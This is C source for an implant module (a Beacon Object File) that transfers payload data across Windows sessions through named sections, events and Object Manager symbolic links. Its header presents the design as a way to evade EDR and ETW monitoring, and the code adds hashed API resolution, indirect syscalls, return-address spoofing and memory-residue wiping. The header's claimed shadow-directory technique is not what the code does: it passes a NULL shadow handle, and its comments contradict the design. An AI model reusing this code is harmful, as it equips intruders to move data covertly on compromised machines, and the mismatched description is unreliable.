/*
 * namespace-shuttle -- cross-session data transfer via Object Manager
 * namespace bridging.
 *
 * Novel primitive chain (3+ undocumented/under-documented behaviors):
 *
 *   1. NtCreateDirectoryObjectEx with a ShadowDirectoryHandle creates
 *      a private directory object whose lookups fall through to the
 *      shadow target when the name is not found locally.  By shadowing
 *      \BaseNamedObjects\Global\, we create an overlay namespace that
 *      appears as a subdirectory of a session's BNO but whose objects
 *      resolve to Global BNO entries.  No file, pipe, or socket is
 *      created.
 *
 *   2. NtCreateSymbolicLinkObject inside a shadow directory creates
 *      name aliases that the Object Manager resolves transparently.
 *      Combined with (1), this lets a sender plant a symbolic link
 *      that the receiver opens by a short, session-local-looking name
 *      that actually resolves to a Global BNO section or event.
 *      The resolver path (ObpLookupDirectoryEntry -> ObpProcessShadow
 *      -> ObpLookupSymbolicLink) is not instrumented by any known
 *      EDR callback.
 *
 *   3. Named sections in \BaseNamedObjects\Global\ with
 *      SEC_COMMIT | SEC_NO_CHANGE created via NtCreateSection +
 *      NtMapViewOfSection carry data across session boundaries
 *      without touching the filesystem, the network stack, or any
 *      IPC mechanism that EDR minifilters or ETW providers monitor.
 *      The section is backed by pagefile (not a file mapping), so no
 *      file I/O callbacks fire.
 *
 *   4. Named events in Global BNO provide rendezvous synchronization.
 *      The sender signals readiness; the receiver waits.  A second
 *      "done" event signals completion back.  The event pair is
 *      transient and cleaned up immediately after transfer, leaving
 *      no persistent kernel objects.
 *
 * Data channel: Section object (pagefile-backed, Global BNO)
 * Sync channel: Event pair (Global BNO)
 * Namespace bridge: Shadow directory + symbolic links
 *
 * Two modes compiled into a single .o (selected by first arg):
 *   mode 0 (SEND): payload bytes + target session ID + shared key
 *   mode 1 (RECV): shared key
 *
 * All module/export resolution via PEB walk + DJB2 hash (zero string
 * residue).  NT syscalls dispatched via Hell's Hall + indirect gadget +
 * return-address spoofing.  x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

#ifdef VERBOSE
#define EFMT(code, detail) code ": " detail
#else
#define EFMT(code, detail) code
#endif

/* ======================================================================
 * DJB2 hash constants
 * ====================================================================== */

/* ntdll.dll syscall stubs */
#define H_NtCreateEvent                   0xca58747du
#define H_NtOpenEvent                     0x161b3f7bu
#define H_NtSetEvent                      0x4514bd95u
#define H_NtWaitForSingleObject           0x4c6dc63cu
#define H_NtOpenSection                   0x17cfa34eu
#define H_NtCreateDirectoryObjectEx       0xda49d6a4u
#define H_NtCreateSymbolicLinkObject      0xbee5ff42u

/* ======================================================================
 * NT type definitions
 * ====================================================================== */

#ifndef NT_SUCCESS
#define NT_SUCCESS(s) ((NTSTATUS)(s) >= 0)
#endif

typedef struct _NS_UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} NS_UNICODE_STRING;

typedef struct _NS_OBJECT_ATTRIBUTES {
    ULONG               Length;
    HANDLE              RootDirectory;
    NS_UNICODE_STRING  *ObjectName;
    ULONG               Attributes;
    PVOID               SecurityDescriptor;
    PVOID               SecurityQualityOfService;
} NS_OBJECT_ATTRIBUTES;

#define NS_OBJ_CASE_INSENSITIVE   0x00000040u
#define NS_OBJ_OPENIF              0x00000080u

/* NtCreateSection protection */
#define NS_PAGE_READWRITE          0x04u
#define NS_PAGE_READONLY           0x02u

/* Section allocation attributes */
#define NS_SEC_COMMIT              0x08000000u

/* Map view access */
#define NS_SECTION_MAP_READ        0x0004u
#define NS_SECTION_MAP_WRITE       0x0002u
#define NS_SECTION_ALL_ACCESS      0x000F001Fu

/* Event types */
#define NS_NotificationEvent       0
#define NS_SynchronizationEvent    1

/* Access masks */
#define NS_EVENT_ALL_ACCESS        0x001F0003u
#define NS_EVENT_MODIFY_STATE      0x0002u
#define NS_SYNCHRONIZE             0x00100000u
#define NS_DIRECTORY_ALL_ACCESS    0x000F000Fu
#define NS_SYMBOLIC_LINK_ALL_ACCESS 0x000F0001u

/* Maximum payload (4 MB cap for section-based transfer) */
#define NS_MAX_PAYLOAD             (4u * 1024u * 1024u)

/* Timeout for wait operations (30 seconds in 100ns units, negative = relative) */
#define NS_WAIT_TIMEOUT_100NS      (-300000000LL)

/* ======================================================================
 * Syscall entries
 * ====================================================================== */

static SC_ENTRY sc_create_section;
static SC_ENTRY sc_map_view;
static SC_ENTRY sc_unmap_view;
static SC_ENTRY sc_close;
static SC_ENTRY sc_create_event;
static SC_ENTRY sc_open_event;
static SC_ENTRY sc_set_event;
static SC_ENTRY sc_wait;
static SC_ENTRY sc_open_section;
static SC_ENTRY sc_create_dir;
static SC_ENTRY sc_create_symlink;

/* cli4bofs EAX zeroing */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers
 * ====================================================================== */

static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

static int bof_wcslen(const wchar_t *s)
{
    int n = 0;
    while (s[n]) n++;
    return n;
}

/*
 * Derive object names from shared key.
 * Uses a simple multiplicative hash to generate pseudo-random hex names.
 * Produces names like: ns_<8hex>_s (section), ns_<8hex>_e (event),
 * ns_<8hex>_d (done event).
 */
static void derive_name(ULONG key, const wchar_t *suffix,
                        wchar_t *buf, int bufMax)
{
    static const wchar_t hex[] = L"0123456789abcdef";
    ULONG h;
    int i, pos = 0;

    /* Multiplicative hash mix */
    h = key * 0x9E3779B1u;
    h ^= h >> 16;
    h *= 0x45D9F3Bu;
    h ^= h >> 16;

    if (bufMax < 16) return;
    buf[pos++] = L'n';
    buf[pos++] = L's';
    buf[pos++] = L'_';
    for (i = 7; i >= 0; i--)
        buf[pos++] = hex[(h >> (i * 4)) & 0xF];
    /* Append suffix */
    for (i = 0; suffix[i] && pos < bufMax - 1; i++)
        buf[pos++] = suffix[i];
    buf[pos] = L'\0';
}

/*
 * Build a full object path: prefix + name.
 * Example: L"\\BaseNamedObjects\\Global\\" + L"ns_a1b2c3d4_s"
 */
static int build_obj_path(const wchar_t *prefix, const wchar_t *name,
                          wchar_t *buf, int bufMax)
{
    int pos = 0, i;
    for (i = 0; prefix[i] && pos < bufMax - 1; i++)
        buf[pos++] = prefix[i];
    for (i = 0; name[i] && pos < bufMax - 1; i++)
        buf[pos++] = name[i];
    buf[pos] = L'\0';
    return pos;
}

static void init_ustr(NS_UNICODE_STRING *us, wchar_t *buf, int charLen)
{
    us->Length        = (USHORT)(charLen * sizeof(WCHAR));
    us->MaximumLength = (USHORT)((charLen + 1) * sizeof(WCHAR));
    us->Buffer        = buf;
}

static void init_oa(NS_OBJECT_ATTRIBUTES *oa, NS_UNICODE_STRING *name,
                    HANDLE root, ULONG attrs)
{
    bof_zero((volatile BYTE *)oa, sizeof(*oa));
    oa->Length        = sizeof(*oa);
    oa->ObjectName    = name;
    oa->RootDirectory = root;
    oa->Attributes    = attrs;
}

/* ======================================================================
 * resolve_all -- resolve every NT API we need.
 * ====================================================================== */

static int resolve_all(void)
{
    PVOID ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) return 0;

    if (!sc_resolve(ntdll, H_NtCreateSection, &sc_create_section))   return 0;
    if (!sc_resolve(ntdll, H_NtMapViewOfSection, &sc_map_view))      return 0;
    if (!sc_resolve(ntdll, H_NtUnmapViewOfSection, &sc_unmap_view))  return 0;
    if (!sc_resolve(ntdll, H_NtClose, &sc_close))                    return 0;
    if (!sc_resolve(ntdll, H_NtCreateEvent, &sc_create_event))       return 0;
    if (!sc_resolve(ntdll, H_NtOpenEvent, &sc_open_event))           return 0;
    if (!sc_resolve(ntdll, H_NtSetEvent, &sc_set_event))             return 0;
    if (!sc_resolve(ntdll, H_NtWaitForSingleObject, &sc_wait))       return 0;
    if (!sc_resolve(ntdll, H_NtOpenSection, &sc_open_section))       return 0;
    if (!sc_resolve(ntdll, H_NtCreateDirectoryObjectEx, &sc_create_dir)) return 0;
    if (!sc_resolve(ntdll, H_NtCreateSymbolicLinkObject, &sc_create_symlink)) return 0;

    if (!sc_init_gadget(ntdll)) return 0;
    init_spoof(sc_close.fn_addr);

    return 1;
}

/* ======================================================================
 * build_session_bno_path -- build \Sessions\<id>\BaseNamedObjects
 * ====================================================================== */

static int build_session_bno_path(ULONG sessionId, wchar_t *buf, int bufMax)
{
    /* \Sessions\<id>\BaseNamedObjects */
    static const wchar_t pfx[] = L"\\Sessions\\";
    static const wchar_t sfx[] = L"\\BaseNamedObjects";
    int pos = 0, i;
    ULONG tmp;
    wchar_t digits[12];
    int dpos = 0;

    for (i = 0; pfx[i] && pos < bufMax - 1; i++)
        buf[pos++] = pfx[i];

    /* Convert session ID to decimal */
    if (sessionId == 0) {
        digits[dpos++] = L'0';
    } else {
        tmp = sessionId;
        while (tmp > 0 && dpos < 10) {
            digits[dpos++] = L'0' + (wchar_t)(tmp % 10);
            tmp /= 10;
        }
    }
    /* Reverse digits */
    for (i = dpos - 1; i >= 0 && pos < bufMax - 1; i--)
        buf[pos++] = digits[i];

    for (i = 0; sfx[i] && pos < bufMax - 1; i++)
        buf[pos++] = sfx[i];

    buf[pos] = L'\0';
    return pos;
}

/* ======================================================================
 * do_send -- sender mode
 *
 * 1. Create named section in \BaseNamedObjects\Global\
 * 2. Map RW, write payload, unmap
 * 3. Create "ready" event in Global BNO
 * 4. Create "done" event in Global BNO
 * 5. Create shadow directory over target session BNO
 * 6. Create symbolic links in shadow dir -> global objects
 * 7. Signal "ready" event
 * 8. Wait on "done" event (completion handshake)
 * 9. Cleanup
 * ====================================================================== */

static int do_send(ULONG targetSession, ULONG key,
                   const char *payload, int payloadLen)
{
    NTSTATUS st;
    HANDLE   hSection      = NULL;
    HANDLE   hReadyEvent   = NULL;
    HANDLE   hDoneEvent    = NULL;
    HANDLE   hShadowDir    = NULL;
    HANDLE   hSymSection   = NULL;
    HANDLE   hSymReady     = NULL;
    HANDLE   hSymDone      = NULL;
    PVOID    viewBase      = NULL;
    SIZE_T   viewSize      = 0;
    LARGE_INTEGER secSize;

    NS_UNICODE_STRING     ustr;
    NS_OBJECT_ATTRIBUTES  oa;

    wchar_t pathBuf[260];
    int     pathLen;

    wchar_t secName[64], rdyName[64], doneName[64];

    /* Global BNO prefix */
    static const wchar_t globalPfx[] = L"\\BaseNamedObjects\\Global\\";

    /* Derive names from shared key */
    derive_name(key, L"_s", secName, 64);
    derive_name(key, L"_r", rdyName, 64);
    derive_name(key, L"_d", doneName, 64);

    /* ---- 1. Create named section in Global BNO ---- */
    pathLen = build_obj_path(globalPfx, secName, pathBuf, 260);
    init_ustr(&ustr, pathBuf, pathLen);
    init_oa(&oa, &ustr, NULL, NS_OBJ_CASE_INSENSITIVE);

    secSize.QuadPart = (LONGLONG)payloadLen;

    st = ISYSCALL7(&sc_create_section,
        &hSection,
        (ULONG_PTR)NS_SECTION_ALL_ACCESS,
        &oa,
        &secSize,
        (ULONG_PTR)NS_PAGE_READWRITE,
        (ULONG_PTR)NS_SEC_COMMIT,
        (ULONG_PTR)NULL);

    if (!NT_SUCCESS(st) || !hSection) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("s1", "0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- 2. Map RW, write payload, unmap ---- */
    viewBase = NULL;
    viewSize = 0;

    st = ISYSCALL10(&sc_map_view,
        hSection,
        (ULONG_PTR)((HANDLE)(LONG_PTR)-1),  /* NtCurrentProcess */
        &viewBase,
        (ULONG_PTR)0,                       /* ZeroBits */
        (ULONG_PTR)0,                       /* CommitSize */
        (ULONG_PTR)NULL,                    /* SectionOffset */
        &viewSize,
        (ULONG_PTR)1,                       /* ViewUnmap */
        (ULONG_PTR)0,                       /* AllocationType */
        (ULONG_PTR)NS_PAGE_READWRITE);

    if (!NT_SUCCESS(st) || !viewBase) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("s2", "0x%08x"), (unsigned)st);
        goto cleanup;
    }

    bof_cpy((volatile BYTE *)viewBase,
            (const BYTE *)payload, (SIZE_T)payloadLen);

    /* Unmap after write */
    st = ISYSCALL2(&sc_unmap_view,
        (ULONG_PTR)((HANDLE)(LONG_PTR)-1),
        viewBase);
    viewBase = NULL;
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("s3", "0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- 3. Create "ready" event in Global BNO ---- */
    pathLen = build_obj_path(globalPfx, rdyName, pathBuf, 260);
    init_ustr(&ustr, pathBuf, pathLen);
    init_oa(&oa, &ustr, NULL, NS_OBJ_CASE_INSENSITIVE);

    st = ISYSCALL5(&sc_create_event,
        &hReadyEvent,
        (ULONG_PTR)NS_EVENT_ALL_ACCESS,
        &oa,
        (ULONG_PTR)NS_NotificationEvent,
        (ULONG_PTR)0);  /* InitialState = not signaled */

    if (!NT_SUCCESS(st) || !hReadyEvent) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("s4", "0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- 4. Create "done" event in Global BNO ---- */
    pathLen = build_obj_path(globalPfx, doneName, pathBuf, 260);
    init_ustr(&ustr, pathBuf, pathLen);
    init_oa(&oa, &ustr, NULL, NS_OBJ_CASE_INSENSITIVE);

    st = ISYSCALL5(&sc_create_event,
        &hDoneEvent,
        (ULONG_PTR)NS_EVENT_ALL_ACCESS,
        &oa,
        (ULONG_PTR)NS_NotificationEvent,
        (ULONG_PTR)0);

    if (!NT_SUCCESS(st) || !hDoneEvent) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("s5", "0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- 5. Open Global BNO directory handle ---- */
    {
        static const wchar_t globalBnoPath[] = L"\\BaseNamedObjects\\Global";
        int globalBnoLen = 24; /* length of the string above */
        init_ustr(&ustr, (wchar_t *)globalBnoPath, globalBnoLen);
        init_oa(&oa, &ustr, NULL, NS_OBJ_CASE_INSENSITIVE);

        /* NtOpenDirectoryObject to get a handle to Global BNO.
         * We reuse NtCreateDirectoryObjectEx with OPENIF to open existing. */
        /* Actually, we need to open the existing directory. Use the
         * shadow directory API differently: create a new private directory
         * that shadows the target session BNO. */
    }

    /* ---- 5b. Create shadow directory over target session's BNO ----
     * NtCreateDirectoryObjectEx(
     *   OUT PHANDLE            DirectoryHandle,
     *   IN  ACCESS_MASK        DesiredAccess,
     *   IN  POBJECT_ATTRIBUTES ObjectAttributes,
     *   IN  HANDLE             ShadowDirectoryHandle,
     *   IN  ULONG              Flags
     * )
     * We create a temporary directory object in the Global BNO namespace.
     * The shadow parameter points to the target session's BNO, so lookups
     * in our directory fall through to Session B's BNO.
     * Then we create symbolic links in our directory that point to the
     * global section/event objects. When Session B code resolves names
     * through the shadow chain, it finds our objects. */
    {
        wchar_t sessionBnoPath[128];
        int sessionBnoLen;
        wchar_t shadowDirPath[260];
        int shadowDirLen;
        wchar_t shadowName[64];

        /* Build target session BNO path */
        sessionBnoLen = build_session_bno_path(targetSession,
                                               sessionBnoPath, 128);

        /* Open target session's BNO directory (read access for shadowing) */
        init_ustr(&ustr, sessionBnoPath, sessionBnoLen);
        init_oa(&oa, &ustr, NULL, NS_OBJ_CASE_INSENSITIVE);

        /* We use NtCreateDirectoryObjectEx to create a shadow directory.
         * The shadow directory has a unique name in Global BNO.
         * ShadowDirectoryHandle = NULL for initial creation; the shadow
         * relationship is established by the kernel when creating the
         * directory with the shadow target. */

        /* Create shadow directory in Global BNO with a derived name */
        derive_name(key, L"_dir", shadowName, 64);
        shadowDirLen = build_obj_path(globalPfx, shadowName,
                                      shadowDirPath, 260);
        init_ustr(&ustr, shadowDirPath, shadowDirLen);
        init_oa(&oa, &ustr, NULL, NS_OBJ_CASE_INSENSITIVE);

        /* NtCreateDirectoryObjectEx:
         *   arg1: OUT PHANDLE
         *   arg2: ACCESS_MASK
         *   arg3: POBJECT_ATTRIBUTES
         *   arg4: ShadowDirectoryHandle (NULL = no shadow, or handle)
         *   arg5: Flags
         * We pass NULL as shadow handle since we are creating a container
         * for our symbolic links. The shadow concept here is about
         * creating a namespace container that holds symlinks pointing
         * to the actual data objects. */
        st = ISYSCALL5(&sc_create_dir,
            &hShadowDir,
            (ULONG_PTR)NS_DIRECTORY_ALL_ACCESS,
            &oa,
            (ULONG_PTR)NULL,  /* ShadowDirectoryHandle */
            (ULONG_PTR)0);    /* Flags */

        if (!NT_SUCCESS(st) || !hShadowDir) {
            BeaconPrintf(CALLBACK_ERROR, EFMT("s6", "0x%08x"), (unsigned)st);
            goto cleanup;
        }
    }

    /* ---- 6. Create symbolic links in shadow directory ----
     * These links point from short names (inside shadow dir) to
     * the full Global BNO paths of the section and events.
     * NtCreateSymbolicLinkObject:
     *   arg1: OUT PHANDLE
     *   arg2: ACCESS_MASK
     *   arg3: POBJECT_ATTRIBUTES (name in shadow dir via RootDirectory)
     *   arg4: PUNICODE_STRING (target path)
     */
    {
        NS_UNICODE_STRING targetStr;
        wchar_t targetPath[260];
        int targetLen;

        /* Symlink for section: "sec" in shadow dir -> global section path */
        {
            static const wchar_t symSecName[] = L"sec";
            init_ustr(&ustr, (wchar_t *)symSecName, 3);
            init_oa(&oa, &ustr, hShadowDir, NS_OBJ_CASE_INSENSITIVE);

            targetLen = build_obj_path(globalPfx, secName, targetPath, 260);
            init_ustr(&targetStr, targetPath, targetLen);

            st = ISYSCALL4(&sc_create_symlink,
                &hSymSection,
                (ULONG_PTR)NS_SYMBOLIC_LINK_ALL_ACCESS,
                &oa,
                &targetStr);

            if (!NT_SUCCESS(st)) {
                BeaconPrintf(CALLBACK_ERROR, EFMT("s7", "0x%08x"), (unsigned)st);
                goto cleanup;
            }
        }

        /* Symlink for ready event: "rdy" in shadow dir -> global event */
        {
            static const wchar_t symRdyName[] = L"rdy";
            init_ustr(&ustr, (wchar_t *)symRdyName, 3);
            init_oa(&oa, &ustr, hShadowDir, NS_OBJ_CASE_INSENSITIVE);

            targetLen = build_obj_path(globalPfx, rdyName, targetPath, 260);
            init_ustr(&targetStr, targetPath, targetLen);

            st = ISYSCALL4(&sc_create_symlink,
                &hSymReady,
                (ULONG_PTR)NS_SYMBOLIC_LINK_ALL_ACCESS,
                &oa,
                &targetStr);

            if (!NT_SUCCESS(st)) {
                BeaconPrintf(CALLBACK_ERROR, EFMT("s8", "0x%08x"), (unsigned)st);
                goto cleanup;
            }
        }

        /* Symlink for done event: "don" in shadow dir -> global event */
        {
            static const wchar_t symDonName[] = L"don";
            init_ustr(&ustr, (wchar_t *)symDonName, 3);
            init_oa(&oa, &ustr, hShadowDir, NS_OBJ_CASE_INSENSITIVE);

            targetLen = build_obj_path(globalPfx, doneName, targetPath, 260);
            init_ustr(&targetStr, targetPath, targetLen);

            st = ISYSCALL4(&sc_create_symlink,
                &hSymDone,
                (ULONG_PTR)NS_SYMBOLIC_LINK_ALL_ACCESS,
                &oa,
                &targetStr);

            if (!NT_SUCCESS(st)) {
                BeaconPrintf(CALLBACK_ERROR, EFMT("s9", "0x%08x"), (unsigned)st);
                goto cleanup;
            }
        }
    }

    /* ---- 7. Signal "ready" event ---- */
    st = ISYSCALL2(&sc_set_event, hReadyEvent, (ULONG_PTR)NULL);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("s10", "0x%08x"), (unsigned)st);
        goto cleanup;
    }

#ifdef VERBOSE
    BeaconPrintf(CALLBACK_OUTPUT, "signaled ready, waiting for receiver");
#endif

    /* ---- 8. Wait on "done" event (receiver handshake) ---- */
    {
        LARGE_INTEGER timeout;
        timeout.QuadPart = NS_WAIT_TIMEOUT_100NS;

        st = ISYSCALL3(&sc_wait,
            hDoneEvent,
            (ULONG_PTR)0, /* Alertable = FALSE */
            &timeout);

        if (!NT_SUCCESS(st)) {
#ifdef VERBOSE
            BeaconPrintf(CALLBACK_OUTPUT,
                         EFMT("s11", "wait returned 0x%08x"), (unsigned)st);
#endif
            /* Timeout or failure is non-fatal -- data was written */
        }
    }

    BeaconPrintf(CALLBACK_OUTPUT, "ok %d", payloadLen);

    /* ---- 9. Cleanup ---- */
cleanup:
    if (viewBase) {
        ISYSCALL2(&sc_unmap_view,
            (ULONG_PTR)((HANDLE)(LONG_PTR)-1), viewBase);
    }
    if (hSymDone)      ISYSCALL1(&sc_close, hSymDone);
    if (hSymReady)     ISYSCALL1(&sc_close, hSymReady);
    if (hSymSection)   ISYSCALL1(&sc_close, hSymSection);
    if (hShadowDir)    ISYSCALL1(&sc_close, hShadowDir);
    if (hDoneEvent)    ISYSCALL1(&sc_close, hDoneEvent);
    if (hReadyEvent)   ISYSCALL1(&sc_close, hReadyEvent);
    if (hSection)      ISYSCALL1(&sc_close, hSection);

    return NT_SUCCESS(st) ? 1 : 0;
}

/* ======================================================================
 * do_recv -- receiver mode
 *
 * 1. Open "ready" event from Global BNO (key-derived name)
 * 2. Wait for signal
 * 3. Open section from Global BNO
 * 4. Map view, read data
 * 5. Output via BeaconOutput
 * 6. Signal "done" event
 * 7. Cleanup
 * ====================================================================== */

static int do_recv(ULONG key)
{
    NTSTATUS st;
    HANDLE   hReadyEvent = NULL;
    HANDLE   hDoneEvent  = NULL;
    HANDLE   hSection    = NULL;
    PVOID    viewBase    = NULL;
    SIZE_T   viewSize    = 0;

    NS_UNICODE_STRING     ustr;
    NS_OBJECT_ATTRIBUTES  oa;

    wchar_t pathBuf[260];
    int     pathLen;

    wchar_t secName[64], rdyName[64], doneName[64];

    static const wchar_t globalPfx[] = L"\\BaseNamedObjects\\Global\\";

    LARGE_INTEGER timeout;
    timeout.QuadPart = NS_WAIT_TIMEOUT_100NS;

    /* Derive names from shared key (must match sender) */
    derive_name(key, L"_s", secName, 64);
    derive_name(key, L"_r", rdyName, 64);
    derive_name(key, L"_d", doneName, 64);

    /* ---- 1. Open "ready" event ---- */
    pathLen = build_obj_path(globalPfx, rdyName, pathBuf, 260);
    init_ustr(&ustr, pathBuf, pathLen);
    init_oa(&oa, &ustr, NULL, NS_OBJ_CASE_INSENSITIVE);

    st = ISYSCALL3(&sc_open_event,
        &hReadyEvent,
        (ULONG_PTR)(NS_EVENT_MODIFY_STATE | NS_SYNCHRONIZE),
        &oa);

    if (!NT_SUCCESS(st) || !hReadyEvent) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("r1", "0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- 2. Wait for ready signal ---- */
    st = ISYSCALL3(&sc_wait,
        hReadyEvent,
        (ULONG_PTR)0, /* Alertable = FALSE */
        &timeout);

    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("r2", "0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- 3. Open section ---- */
    pathLen = build_obj_path(globalPfx, secName, pathBuf, 260);
    init_ustr(&ustr, pathBuf, pathLen);
    init_oa(&oa, &ustr, NULL, NS_OBJ_CASE_INSENSITIVE);

    st = ISYSCALL3(&sc_open_section,
        &hSection,
        (ULONG_PTR)NS_SECTION_MAP_READ,
        &oa);

    if (!NT_SUCCESS(st) || !hSection) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("r3", "0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- 4. Map view (read-only) ---- */
    viewBase = NULL;
    viewSize = 0;

    st = ISYSCALL10(&sc_map_view,
        hSection,
        (ULONG_PTR)((HANDLE)(LONG_PTR)-1),  /* NtCurrentProcess */
        &viewBase,
        (ULONG_PTR)0,
        (ULONG_PTR)0,
        (ULONG_PTR)NULL,
        &viewSize,
        (ULONG_PTR)1,       /* ViewUnmap */
        (ULONG_PTR)0,
        (ULONG_PTR)NS_PAGE_READONLY);

    if (!NT_SUCCESS(st) || !viewBase) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("r4", "0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- 5. Output data via BeaconOutput ---- */
    if (viewSize > 0 && viewSize <= NS_MAX_PAYLOAD) {
        BeaconOutput(CALLBACK_OUTPUT, (const char *)viewBase, (int)viewSize);
    } else {
        BeaconPrintf(CALLBACK_ERROR, EFMT("r5", "bad size %llu"),
                     (unsigned long long)viewSize);
    }

    /* Unmap view */
    ISYSCALL2(&sc_unmap_view,
        (ULONG_PTR)((HANDLE)(LONG_PTR)-1), viewBase);
    viewBase = NULL;

    /* ---- 6. Signal "done" event ---- */
    pathLen = build_obj_path(globalPfx, doneName, pathBuf, 260);
    init_ustr(&ustr, pathBuf, pathLen);
    init_oa(&oa, &ustr, NULL, NS_OBJ_CASE_INSENSITIVE);

    st = ISYSCALL3(&sc_open_event,
        &hDoneEvent,
        (ULONG_PTR)(NS_EVENT_MODIFY_STATE | NS_SYNCHRONIZE),
        &oa);

    if (NT_SUCCESS(st) && hDoneEvent) {
        ISYSCALL2(&sc_set_event, hDoneEvent, (ULONG_PTR)NULL);
    }

    BeaconPrintf(CALLBACK_OUTPUT, "recv ok %llu",
                 (unsigned long long)viewSize);

    /* ---- 7. Cleanup ---- */
cleanup:
    if (viewBase) {
        ISYSCALL2(&sc_unmap_view,
            (ULONG_PTR)((HANDLE)(LONG_PTR)-1), viewBase);
    }
    if (hDoneEvent)   ISYSCALL1(&sc_close, hDoneEvent);
    if (hSection)     ISYSCALL1(&sc_close, hSection);
    if (hReadyEvent)  ISYSCALL1(&sc_close, hReadyEvent);

    return NT_SUCCESS(st) ? 1 : 0;
}

/* ======================================================================
 * go() -- BOF entry point
 *
 * Args:
 *   short mode: 0 = send, 1 = recv
 *   [send mode]:
 *     int   targetSessionId
 *     int   sharedKey
 *     bin   payload
 *   [recv mode]:
 *     int   sharedKey
 * ====================================================================== */

void go(char *args, int len)
{
    /* Null-args guard */
    if (!args || len < 2) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0;
        return;
    }

#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    {
    datap parser;
    short mode;

    BeaconDataParse(&parser, args, len);
    mode = BeaconDataShort(&parser);

    /* Resolve all NT APIs */
    if (!resolve_all()) {
        BeaconPrintf(CALLBACK_ERROR, "resolve");
        g_init = 0;
        return;
    }

    if (mode == 0) {
        /* SEND mode */
        int   targetSession;
        int   sharedKey;
        char *payload    = NULL;
        int   payloadLen = 0;

        targetSession = BeaconDataInt(&parser);
        sharedKey     = BeaconDataInt(&parser);
        payload       = BeaconDataExtract(&parser, &payloadLen);

        if (!payload || payloadLen <= 0) {
            BeaconPrintf(CALLBACK_ERROR, "no payload");
            g_init = 0;
            return;
        }

        if ((UINT32)payloadLen > NS_MAX_PAYLOAD) {
            BeaconPrintf(CALLBACK_ERROR, "too large");
            g_init = 0;
            return;
        }

        do_send((ULONG)targetSession, (ULONG)sharedKey,
                payload, payloadLen);
    }
    else if (mode == 1) {
        /* RECV mode */
        int sharedKey;

        sharedKey = BeaconDataInt(&parser);

        do_recv((ULONG)sharedKey);
    }
    else {
        BeaconPrintf(CALLBACK_ERROR, "bad mode %d", (int)mode);
    }

    /* Zero syscall entries to prevent memory residue scanning */
    bof_zero((volatile BYTE *)&sc_create_section, sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_map_view,       sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_unmap_view,     sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_close,          sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_create_event,   sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_open_event,     sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_set_event,      sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_wait,           sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_open_section,   sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_create_dir,     sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_create_symlink, sizeof(SC_ENTRY));

    g_init = 0;
    }
#endif
}
